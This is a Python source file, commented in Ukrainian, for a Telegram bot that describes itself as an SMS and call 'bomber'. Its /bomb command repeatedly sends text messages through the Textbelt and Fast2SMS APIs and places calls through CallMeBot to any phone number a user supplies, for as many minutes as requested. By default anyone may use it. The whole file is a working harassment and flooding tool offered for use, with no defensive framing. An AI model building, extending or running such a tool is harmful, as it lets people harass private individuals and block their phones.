import os
import logging
import asyncio
import time
import requests
from datetime import datetime, timedelta
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes

# ========== КОНФІГУРАЦІЯ ==========
TOKEN = os.getenv("TELEGRAM_BOT_TOKEN")
ALLOWED_USERS = os.getenv("ALLOWED_USERS", "").split(",")  # список user_id через кому (опціонально)
# Ключі для API сервісів (зчитуємо з середовища)
TEXTBELT_KEY = os.getenv("TEXTBELT_KEY", "")
FAST2SMS_KEY = os.getenv("FAST2SMS_KEY", "")
CALLMEBOT_KEY = os.getenv("CALLMEBOT_KEY", "")
# ==================================

logging.basicConfig(level=logging.INFO)

# Перевірка доступу (якщо ALLOWED_USERS задано)
def is_allowed(user_id):
    if not ALLOWED_USERS or ALLOWED_USERS == [""]:
        return True
    return str(user_id) in ALLOWED_USERS

# ========== ФУНКЦІЇ ВІДПРАВКИ ==========
def send_sms_textbelt(phone, msg):
    if not TEXTBELT_KEY:
        return False
    url = "https://textbelt.com/text"
    data = {"phone": phone, "message": msg, "key": TEXTBELT_KEY}
    try:
        resp = requests.post(url, json=data, timeout=10)
        return resp.status_code == 200 and resp.json().get("success")
    except:
        return False

def send_sms_fast2sms(phone, msg):
    if not FAST2SMS_KEY:
        return False
    url = "https://www.fast2sms.com/dev/bulkV2"
    headers = {"authorization": FAST2SMS_KEY}
    params = {
        "sender_id": "TXTIND",
        "message": msg,
        "language": "english",
        "route": "v3",
        "numbers": phone.replace("+", "")
    }
    try:
        resp = requests.get(url, headers=headers, params=params, timeout=10)
        return resp.status_code == 200
    except:
        return False

def send_call_callmebot(phone, msg):
    if not CALLMEBOT_KEY:
        return False
    url = "https://api.callmebot.com/phone/call.php"
    params = {"phone": phone, "text": msg, "apikey": CALLMEBOT_KEY}
    try:
        resp = requests.get(url, params=params, timeout=10)
        return resp.status_code == 200
    except:
        return False

# Список методів (можна легко додавати нові)
SMS_METHODS = [send_sms_textbelt, send_sms_fast2sms]
CALL_METHODS = [send_call_callmebot]
# =======================================

async def bombing_task(phone: str, message: str, duration_minutes: int, update: Update):
    """Фонова задача, яка виконує бомбінг протягом вказаного часу."""
    end_time = datetime.now() + timedelta(minutes=duration_minutes)
    sms_index = 0
    call_index = 0
    await update.message.reply_text(f"Бомбер запущено на номер {phone} на {duration_minutes} хв.")

    while datetime.now() < end_time:
        # Відправка SMS
        if sms_index < len(SMS_METHODS):
            method = SMS_METHODS[sms_index % len(SMS_METHODS)]
            try:
                success = method(phone, message)
                status = "✓" if success else "✗"
                logging.info(f"SMS {method.__name__}: {status}")
            except Exception as e:
                logging.error(f"SMS error: {e}")
            sms_index += 1

        # Дзвінки (рідше, щоб не перевантажувати)
        if call_index < len(CALL_METHODS) and int(datetime.now().timestamp()) % 10 == 0:  # приблизно кожні 10 сек
            method = CALL_METHODS[call_index % len(CALL_METHODS)]
            try:
                success = method(phone, message)
                status = "✓" if success else "✗"
                logging.info(f"Call {method.__name__}: {status}")
            except Exception as e:
                logging.error(f"Call error: {e}")
            call_index += 1

        await asyncio.sleep(2)  # пауза між ітераціями

    await update.message.reply_text(f"Бомбер на номер {phone} завершено.")

# Команда /start
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id):
        await update.message.reply_text("Доступ заборонено.")
        return
    await update.message.reply_text(
        "Привіт! Я бот-бомбер. Використовуй команду:\n"
        "/bomb <номер> <хвилини> <повідомлення>\n"
        "Наприклад: /bomb +380501234567 5 Привіт!"
    )

# Команда /bomb
async def bomb(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id):
        await update.message.reply_text("Доступ заборонено.")
        return

    try:
        phone = context.args[0]
        duration = int(context.args[1])
        message = " ".join(context.args[2:]) if len(context.args) > 2 else "Стандартне повідомлення"
    except (IndexError, ValueError):
        await update.message.reply_text("Неправильний формат. Використовуй: /bomb <номер> <хвилини> <повідомлення>")
        return

    # Запускаємо фонове завдання
    asyncio.create_task(bombing_task(phone, message, duration, update))
    await update.message.reply_text("Завдання прийнято. Бомбер працює у фоновому режимі.")

def main():
    app = Application.builder().token(TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("bomb", bomb))

    logging.info("Бот запущено")
    app.run_polling()

if __name__ == "__main__":
    main()
